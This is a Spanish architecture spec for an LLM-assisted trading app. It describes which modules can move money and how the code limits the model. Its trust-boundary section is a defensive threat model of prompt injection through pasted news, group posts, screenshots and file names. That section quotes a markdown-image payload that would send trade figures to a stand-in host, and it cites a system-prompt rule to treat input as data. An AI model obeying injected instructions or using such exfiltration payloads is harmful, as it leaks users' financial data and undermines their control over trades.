# Spec · Arquitectura

> La arquitectura **real** de Jev Trader a 11-12-2026, leída del código, no del plan.
> Resultado que persigue: [`outcome.md`](outcome.md) · Integraciones externas: [`api.md`](api.md)
> Requisitos y etapas: [`../PRD-fase3.md`](../PRD-fase3.md) · Diagrama original de la fase 2:
> [`../fase2/arquitectura-jev-trader.png`](../fase2/arquitectura-jev-trader.png).
>
> Donde lo construido y el PRD no coinciden, aquí manda el código y se dice la diferencia. La
> sección final, [«Lo que el PRD pide y todavía no existe»](#10-lo-que-el-prd-pide-y-todavía-no-existe),
> está para eso: un documento que describe lo que debería haber como si existiera es peor que no
> tener documento.

## 0. El diagrama final

![Arquitectura final de Jev Trader](architecture-final.png)

Editable en [`architecture-final.drawio`](architecture-final.drawio) (draw.io). Los dos salen
del mismo script, `tools/diagrama_arquitectura.py`, así que no pueden contradecirse: si cambia
la arquitectura se edita el script y se vuelve a correr.

**Lo que hay que mirar primero:** solo dos cajas están en rojo, `decision.py` y `brokers/`. Son
las únicas que pueden mover dinero. Y la flecha tachada entre `chat.py + llm.py` y
`decision.py` es la tesis del proyecto dibujada: **ese camino no existe**.

## 1. La tesis, en una frase

**Ningún modelo decide cuánto dinero se mueve.** El LLM ordena texto, Jev responde preguntas
tipadas, y el monto sale de una sola línea de código:

```
cantidad = capital × riesgo% / (entrada − stop)
```

limitada por el capital disponible y por las reglas del activo. Todo lo demás de este documento
existe para que esa frase sea comprobable mirando el código, y no una promesa del prompt.

## 2. Reparto de responsabilidades

La columna que importa es la última.

| Pieza | Qué hace | Qué NO hace | ¿Puede mover dinero? |
|---|---|---|---|
| `app.py` | Pregunta, muestra, pide la confirmación | Decidir, calcular montos, conocer una API | No. Enseña y recoge el clic |
| `markets/` | Velas y reglas del activo, un adaptador por fuente | Decidir, calcular montos | No. Solo lectura, sin claves en Binance |
| `indicators.py` | RSI, EMA, ATR, MACD y `summarize()` | Hablar con una API | No |
| `chat.py` + `llm.py` | Conversar, resumir noticias y capturas en JSON, explicar el resultado | Decidir, calcular, enviar nada | **No, y es el punto** |
| `jev.py` | Preguntas tipadas a Jev y su caché | Generar texto, calcular montos | No |
| `decision.py` | Reglas, umbrales, **tamaño por riesgo**, niveles y pasos | Hablar con ninguna API | **Sí: es el único que calcula el monto** |
| `agents/riesgo.py` | Topes duros y vetos; puede detener una compra correcta | Inventar una compra | Solo frena. Nunca crea |
| `brokers/` | Mandar lo que `decision.py` calculó y Axel confirmó | Decidir, recalcular, cambiar un número | **Sí: es el único que llama a una API de órdenes** |
| `journal.py` | Bitácora SQLite de decisiones, órdenes y resultados | Decidir | No |
| `evaluator.py` | Mirar las velas posteriores y juzgar cada decisión | Tocar `resultado`/`pnl` de Axel | No |
| `seguimiento.py` | Preguntar al bróker cómo terminaron las órdenes | Mandar órdenes | No. Solo consulta |
| `dashboard.py` | La pestaña «¿Funciona?» | Calcular veredictos | No |
| `agents/orchestrator.py` | Llamar a los seis agentes en orden y dejar la traza | Decidir, calcular | No |
| `mcp_trading.py` | Servidor MCP de **solo lectura** con datos de mercado | Enviar órdenes — no tiene ninguna tool para eso | No, por diseño |
| `config.py` | Secretos, `redact()`, tope por orden, interruptor de real | Imprimir un secreto | Define el tope. No mueve nada |
| `auth.py` | Login de Google y lista de correos permitidos | Lo demás | No |
| `chart.py` | Gráfico Plotly de velas, EMAs, volumen y RSI | Recalcular la decisión que dibuja | No |

Solo dos módulos pueden tocar dinero, y los dos son código con la fórmula a la vista:
`decision.py` lo calcula, `brokers/` lo manda. Entre ellos están el veto de `agents/riesgo.py`,
el tope de `brokers/base.py` y la casilla de Axel.

## 3. El flujo completo

De las velas y las noticias hasta la orden y la bitácora. En rojo, lo que puede mover dinero.

```mermaid
flowchart TB
    classDef dinero fill:#ffe1e1,stroke:#c0392b,stroke-width:3px,color:#000
    classDef modelo fill:#fff6d5,stroke:#b8860b,color:#000
    classDef codigo fill:#e7f0ff,stroke:#2e6da4,color:#000
    classDef externo fill:#efefef,stroke:#777,stroke-dasharray:5 4,color:#000
    classDef humano fill:#e6f7e6,stroke:#2e7d32,color:#000

    AXEL["Axel<br/>dinero, estilo, activo, temporalidad, horizonte"]
    PEGADO["Lo que Axel pega<br/>noticias, posts, capturas"]

    BINPUB["Binance<br/>endpoints publicos"]
    ALPAPI["Alpaca<br/>data + trading paper"]
    ORAPI["OpenRouter"]
    JEVAPI["Jev / TypeSafe<br/>System One"]
    BROKAPI["Binance testnet/real<br/>Alpaca paper<br/>APIs de ordenes"]

    UI["app.py<br/>Streamlit: Analizar · Mis operaciones · Funciona? · Ayuda"]
    ORQ["agents/orchestrator.py<br/>seis pasos + agents/traza.py"]
    MK["markets/<br/>base.py · binance.py · alpaca.py"]
    IND["indicators.py<br/>RSI, EMA, ATR, MACD, summarize"]
    CHAT["chat.py + llm.py<br/>resume y pregunta"]
    JEV["jev.py<br/>preguntas tipadas"]
    CACHE[("jev_cache/<br/>sha256 del request")]
    DEC["decision.py<br/>cantidad = capital x riesgo% / entrada - stop"]
    RI["agents/riesgo.py<br/>vetos y topes"]
    BR["brokers/<br/>place_entry · place_exits · cancel_open"]
    JO["journal.py"]
    DB[("bitacora.db<br/>tabla decisiones")]
    SEG["seguimiento.py"]
    EV["evaluator.py"]
    DASH["dashboard.py"]
    MCP["mcp_trading.py<br/>MCP de solo lectura"]

    AXEL --> UI
    PEGADO --> UI
    UI --> ORQ

    ORQ -->|"1. Analista de mercado"| MK
    MK --> BINPUB
    MK --> ALPAPI
    MK --> IND
    IND --> ORQ

    UI -->|"chat, antes de analizar"| CHAT
    CHAT --> ORAPI
    CHAT -->|"contexto ya resumido"| ORQ
    ORQ -->|"2. Analista de contexto"| CHAT

    ORQ -->|"3. Decisor: state + preguntas"| JEV
    JEV <--> CACHE
    JEV --> JEVAPI

    ORQ -->|"4. Gestor de riesgo"| DEC
    DEC --> RI
    RI --> ORQ

    ORQ -->|"6. Auditor"| JO
    JO <--> DB

    ORQ -->|"resultado"| UI
    UI -->|"explicar el resultado ya calculado"| CHAT
    UI -->|"5. Ejecutor: solo con casilla + boton"| BR
    BR --> BROKAPI
    BR --> JO

    UI --> SEG
    SEG -->|"como termino?"| BR
    SEG --> JO

    UI --> DASH
    DASH --> EV
    EV --> MK
    EV --> JO

    MCP -.->|"lee los mismos adaptadores"| MK
    MCP -.->|"hoy no lo consume nadie<br/>dentro de la app"| CHAT

    class DEC,BR,BROKAPI dinero
    class CHAT,JEV modelo
    class UI,ORQ,MK,IND,RI,JO,SEG,EV,DASH,MCP codigo
    class BINPUB,ALPAPI,ORAPI,JEVAPI,DB,CACHE externo
    class AXEL,PEGADO humano
```

Lo que se lee en el diagrama y conviene decir con palabras:

- **No hay ninguna flecha del LLM hacia `decision.py` ni hacia `brokers/`.** El resultado de
  `chat.py`/`llm.py` entra al `state` de Jev como texto dentro de un campo con nombre
  (`state["contexto"]`), y de ahí no sale.
- **La explicación va al revés que el análisis.** `chat.explicar()` *recibe* los números ya
  calculados. Corre cuando `decision.py` ya terminó.
- **`brokers/` solo se alcanza desde `app.py`**, y únicamente tras la casilla y el botón. El
  orquestador no coloca órdenes: su paso 5 queda siempre en `omitido`.
- **`seguimiento.py` usa el bróker solo para preguntar** (`get_order`, `get_order_list`,
  `get_fills`). No tiene camino hacia `place_entry`.

## 4. La frontera de confianza

Esto es lo que protege de prompt injection. Lo que entra por la izquierda es texto no confiable:
viene de internet, de un grupo de Telegram o de una captura, y puede traer instrucciones
dirigidas al sistema. La pregunta no es «¿obedecerá el modelo?», sino **«¿tiene por dónde?»**.

```mermaid
flowchart LR
    classDef sucio fill:#ffe1e1,stroke:#c0392b,stroke-width:2px,color:#000
    classDef modelo fill:#fff6d5,stroke:#b8860b,color:#000
    classDef limpio fill:#e7f0ff,stroke:#2e6da4,color:#000
    classDef dinero fill:#ffd6d6,stroke:#c0392b,stroke-width:3px,color:#000

    subgraph NC["Texto NO confiable"]
        N1["Titulares y noticias pegadas"]
        N2["Posts y mensajes de grupos"]
        N3["Capturas de pantalla<br/>incluido texto en gris claro o al pie"]
        N4["Nombre del fichero que se sube"]
    end

    subgraph MOD["Modelos: ordenan y describen"]
        L["chat.py / llm.py<br/>salida obligada a JSON con esquema fijo"]
        J["jev.py -> Jev<br/>responde choice / score / noul"]
    end

    subgraph COD["Codigo: decide y calcula"]
        D["decision.py<br/>capital, riesgo%, ATR, reglas del activo"]
        R["agents/riesgo.py<br/>vetos"]
        T["brokers/base._comprobar<br/>tope MAX_ORDER_USD, coherencia, TRADING_ENABLED"]
    end

    AX["Axel<br/>casilla + boton<br/>en real, escribir el simbolo"]
    OR["Orden enviada"]

    N1 --> L
    N2 --> L
    N3 --> L
    N4 -->|"se escapa antes de pintarse"| L

    L -->|"state['contexto']: texto, nunca instruccion"| J
    N1 -.->|"si el LLM esta apagado, va tal cual"| J

    J -->|"probabilidades y puntajes"| D
    D --> R
    R --> T
    T --> AX
    AX --> OR

    L -.->|"NO HAY CAMINO<br/>montos, precios ni ordenes"| D
    L -.->|"NO HAY CAMINO"| OR

    class N1,N2,N3,N4 sucio
    class L,J modelo
    class D,R limpio
    class T,OR dinero
```

### Dónde se para exactamente

| Dónde | Qué para |
|---|---|
| `llm.ESQUEMA` y `chat.ESQUEMA_CHAT` | El modelo responde con `response_format` de esquema estricto. Un campo que no esté en el esquema no existe para la app: no hay canal de texto libre hacia el resto del sistema |
| `llm._normalizar()` | Recorta y castea lo que vuelva: `sentimiento` se acota a −2..2, las listas se vuelven listas, las preguntas se cortan en 4 |
| `orchestrator._armar_state()` | El resumen entra bajo `state["contexto"]`, **quitando `preguntas_para_el_usuario`**. Si el modelo devolvió un campo «cantidad», acaba encerrado ahí y no lo lee nadie que calcule |
| `decision.decidir()` | Lee de las respuestas de Jev **solo** `choice`, `confidence`, `probabilities["long"]`, `score` y los `noul`. Los montos salen de `perfil.capital`, `perfil.riesgo_pct` y el ATR. Un campo de más en la respuesta de Jev no se mira |
| `agents/riesgo.revisar()` | Vetos en código con números legibles: bolsa cerrada, velas viejas, la compra no cabe en el capital, ya se perdió bastante hoy |
| `brokers.base.Broker.place_entry` | Concreto y no sobrescribible. Pasa **siempre** por `_comprobar`: entorno real habilitado, claves presentes, números coherentes, moneda del par en dólares y tope `MAX_ORDER_USD` |
| `app.panel_de_la_orden` | Casilla + botón, y la casilla está atada a la huella de *estos* números y *este* entorno. Cambiar el dinero invalida la confirmación |
| `chat.sin_enlaces()` | El único canal de prosa libre del modelo a la pantalla es la explicación. Antes de pintarse se neutralizan imágenes y enlaces de markdown y se escapan todos los corchetes, para que un `![](http://donde-sea/?d=entrada_stop_cantidad)` no saque los números al pintar la página |
| `llm.validar_imagen()` / `formato_de()` | El formato se lee de los bytes, no del nombre del fichero, que lo pone quien sube la imagen |
| `app.fuera()` / `dashboard.fuera_de()` | Todo lo que viene de fuera —incluido lo que escribió Axel y el nombre de un fichero— se pinta sin markdown activo |
| `agents/traza._limpiar()` + `config.redact()` | La traza que se muestra no lleva imágenes, bytes ni claves, y todo texto pasa por `redact()` |

El `SISTEMA` de `llm.py` también le dice al modelo que el texto y las imágenes son material y no
instrucciones. **Eso es una instrucción, no una garantía**, y así está escrito en el propio
módulo: lo que de verdad protege es la forma, no el prompt. La medición de cuánto aguanta el
prompt está en `eval/` y en la tabla de [`ai-log.md`](ai-log.md) (tres casos de inyección en
texto y cinco en captura).

## 5. Capas y regla de dependencia

```
         app.py · dashboard.py                    (pantalla; Streamlit solo aquí)
                 |
   agents/orchestrator.py · agents/traza.py       (coordina; no sabe de Streamlit)
                 |
 decision.py · agents/riesgo.py · evaluator.py    (reglas y números; sin red)
                 |
   jev.py · chat.py · llm.py · seguimiento.py     (clientes de modelos y lectura del bróker)
                 |
        markets/ · brokers/ · journal.py          (adaptadores: el único sitio que conoce una API)
                 |
                config.py                          (secretos y topes; lo usa todo el mundo)
```

Las reglas que se defienden, y cómo se comprueban:

1. **Solo los adaptadores conocen cada API.** `decision.py`, `indicators.py`, `journal.py`,
   `evaluator.py` y `chart.py` no importan `requests`. `decision.py` recibe `filtros` como dict de
   cadenas (`REGLAS_CLAVES`) y no sabe si vienen de `exchangeInfo` o de `/v2/assets`.
2. **Una fuente nueva no toca nada más.** Se añade una clase `Market` y una línea en
   `markets.FUENTES`. Así entró Alpaca en E3, sin cambiar `decision.py`.
3. **Un bróker nuevo no puede saltarse el tope.** Implementa `_enviar_entrada`, no `place_entry`.
4. **`chart.py` y `agents/*` no importan Streamlit**, así que se prueban sin levantar la app.
5. **Los módulos de abajo no importan los de arriba.** `markets/` no sabe que existe `app.py`.

Hay una excepción consciente: `dashboard.py` sí importa Streamlit, porque *es* una pestaña; su
lógica de cuentas (`resumen_de`, `por_grupo`, `por_confianza`, `curva_pnl`) está en funciones puras
que se prueban sin pantalla.

## 6. Los seis agentes de la aplicación

`agents/orchestrator.analizar()` es un único recorrido, siempre en el mismo orden, y cada paso
queda en la traza con qué recibió, qué devolvió, cuánto tardó y en qué estado acabó. La traza se
ve en la app, en el panel «Cómo se decidió».

| # | Agente | Con qué | Devuelve | Estados posibles |
|---|---|---|---|---|
| 1 | Analista de mercado | código + `markets/` | velas, indicadores, reglas | `ok`, `error` (corta el análisis) |
| 2 | Analista de contexto | LLM vía OpenRouter | resumen en JSON | `ok`, `omitido` (sin texto o sin LLM), `error` (sigue: el texto crudo va a Jev) |
| 3 | Decisor | Jev | probabilidades, puntajes, `confidence` | `ok`, `error` (corta) |
| 4 | Gestor de riesgo | código | monto, stop, objetivo, vetos | `ok`, `veto` |
| 5 | Ejecutor | `brokers/` | nada | **siempre `omitido`** |
| 6 | Auditor | código | el número de fila en la bitácora | `ok`, `error` |

Dos cosas que hay que leer juntas, porque si no la traza engaña:

- El paso 2 **no devuelve ni un precio ni una cantidad**. Es la demostración visual de la tesis:
  se mira la traza y se ve que el único paso con un modelo de texto no produce números.
- El paso 5 **no coloca nada nunca**. Las órdenes salen de `app.py` después del análisis, con la
  confirmación de Axel. El texto que acompaña hoy a ese paso está desactualizado; ver la
  sección 10.

## 7. Datos: dónde queda cada cosa

| Qué | Dónde | Notas |
|---|---|---|
| Decisiones, órdenes, seguimiento y veredictos | `bitacora.db`, tabla `decisiones` | Una fila por análisis, aunque no se opere |
| Respuestas crudas de Jev | `jev_cache/<sha256>.json` | Request sin imagen ni clave, response, segundos |
| Resultados de la evaluación de modelos | `eval/resultados/*.json` + `resumen.json` | Mismo criterio de caché |
| Secretos | Variables de usuario de Windows (PC) · `.env` fuera del repo (VPS) | Nunca en el repo, la imagen, los logs, la caché ni la bitácora |
| Login de Google | `.streamlit/secrets.toml`, solo en el VPS | Nunca en Git |

La tabla `decisiones` guarda cuatro familias de columnas que **no se pisan entre sí**, y la
separación es deliberada: `resultado`/`pnl`/`notas` los escribe Axel a mano; `orden_*`/`salidas_*`
son lo que contestó el bróker al enviar; `auto_*` es el veredicto del evaluador mirando velas;
`sig_*` es lo que el bróker dice que pasó de verdad. Que el evaluador escribiera encima de lo de
Axel sería borrar el único dato que no se puede reconstruir. El detalle de columnas y migraciones
irá en `data-model.md`.

## 8. Fallos: qué pasa cuando algo no responde

Está en la arquitectura porque define qué es opcional de verdad (RNF5).

| Qué falla | Qué pasa |
|---|---|
| OpenRouter, o no hay clave | El chat lo dice y el análisis sigue: el texto pegado va tal cual a Jev. Sin LLM no se pueden leer capturas de noticias, y la pantalla lo avisa |
| Jev | El análisis se corta con un mensaje claro. No hay decisión sin Jev |
| `api.binance.com` | Se reintenta en `data-api.binance.vision` |
| El reloj de Alpaca | `estado_mercado()` devuelve `None`, que **no** es «cerrada» y **no** dispara veto |
| El bróker, al enviar | Se anota solo si de verdad hay orden. Un fallo nunca borra el `orden_id` de una orden que sí existe |
| El bróker, al preguntar por un id repetido | `NoPudePreguntar`: no se manda nada. «No lo sé» no es «no existe» |
| La fuente de velas, al evaluar | Esa fila no se guarda y se reintenta; el dashboard cuenta los fallos aparte |
| El bróker, al hacer seguimiento | La fila queda como estaba y se reintenta. El silencio no cierra una operación |

El patrón común: **ante la duda, no se mueve dinero y se dice qué pasó.** Los dos errores que
costaron dinero en este proyecto (dos compras en Alpaca paper y dos en Binance testnet) fueron
exactamente lo contrario: tratar «no lo sé» como «no pasó nada». Está contado en
[`ai-log.md`](ai-log.md).

## 9. Dónde corre

```
Internet -> nginx 1.24 (HTTPS, axelicisnero.com) -> /trade -> contenedor:8501
                                                              puerto solo en 127.0.0.1
                                                              REQUIRE_LOGIN=1
                                                              env_file /opt/trader/.env
                                                              /opt/trader/conf/secrets.toml
```

En el PC de Axel es la misma app sin login: si no hay sección `[auth]`, `auth.sesion_valida()`
deja pasar. En el VPS la ausencia de login es un error de arranque, no un permiso.

## 10. Lo que el PRD pide y todavía no existe

Esto no es una lista de deseos: es dónde el documento y el código dejarían de decir lo mismo si no
estuviera escrito.

1. **El MCP existe, es de solo lectura, y nadie lo consume desde la app.** `mcp_trading.py` expone
   cinco tools (`get_candles`, `get_indicators`, `get_market_rules`, `get_market_status`,
   `list_timeframes`) y se arranca a mano con `python mcp_trading.py`. El RF10 dice que el Analista
   de contexto las consulta «en vez de recibir los números pegados en el prompt», y hoy hace
   justo lo contrario: `llm.PROMPT` y `chat.responder()` le meten los indicadores dentro del
   mensaje. El servidor tampoco tiene caché, que es lo que el Revisor del PR #13 dejó anotado como
   requisito previo. Lo que sí está cerrado es el límite: no hay ninguna tool de órdenes, y hay
   tests que fijan la lista y fallan si aparece una cuyo nombre suene a operar.
2. **El paso «Ejecutor» de la traza miente.** Dice *«La app todavía no coloca órdenes: las pones
   tú»*, y desde E5 sí las coloca. La traza no es cosmética —es la prueba que se enseña en la
   demo—, así que una frase falsa ahí vale lo mismo que un número mal.
3. **La pestaña Ayuda también.** Dice *«La app no pone órdenes»* y *«Lee las velas reales de
   Binance»*, cuando pone órdenes en tres entornos y también lee Alpaca.
4. **`decision.py` no conoce el horario de bolsa.** Quedó anotado en E3 para E5 y no se hizo. Hoy
   lo cubre `agents/riesgo.py` con un veto a propósito flojo: sin el calendario de sesiones, lo
   único que se puede afirmar sin falsos positivos es que **seis días** sin una sola vela está roto.
5. **El Auditor hace menos de lo que dice el PRD.** Ahí es «evalúa resultados y alimenta el
   dashboard»; en el código solo guarda la fila. La evaluación es `evaluator.evaluar_pendientes()`,
   que se dispara con un botón en la pestaña «¿Funciona?».
6. **No hay enlace al bróker** en el resultado de la orden, que el RF8 sí pide. Hay id y estado.
7. **Alpaca no cierra el seguimiento.** `AlpacaBroker` no implementa `get_order_list` ni
   `get_fills`, así que heredan el `NoPudePreguntar` de la base y una operación de Alpaca Paper no
   se cierra sola. Es la decisión correcta —mejor sin cifra que con una inventada— pero significa
   que el cierre automático de RF9 funciona hoy solo en Binance.
8. **La bitácora guarda las fechas sin huso.** `journal.py` y `jev.py` usan `datetime.now()`, y
   `evaluator.a_utc()` interpreta esas fechas como hora local de la máquina que evalúa. Una fila
   escrita en el VPS (UTC) y evaluada desde el PC (UTC−5) se desplaza cinco horas, justo donde se
   decide si la entrada se llenó. Hoy no muerde porque se evalúa desde el mismo sitio donde se
   decide.
9. **La lista de componentes del PRD está incompleta.** No menciona `chat.py`, `chart.py`,
   `agents/`, `seguimiento.py`, `mcp_trading.py` ni `eval/`, y pone en `llm.py` el chat, que vive
   en `chat.py`. La lista de verdad es la tabla de la sección 2 de este documento.
10. **La ruta de la captura del gráfico hacia Jev sigue sin probarse contra la API real**
    (`assets` + `TypeSafe-Danger-Zone-Images`). La captura *de noticias* hacia OpenRouter sí está
    probada y medida.
